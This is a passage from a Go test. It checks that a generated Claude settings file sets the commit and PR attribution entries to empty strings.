		if err != nil || json.Unmarshal(b, &settings) != nil || settings.Attribution["commit"] != "" || settings.Attribution["pr"] != "" || len(settings.Attribution) < 2 {
			t.Errorf("claude settings without attribution: %s %v", b, err)
		}
	}
}
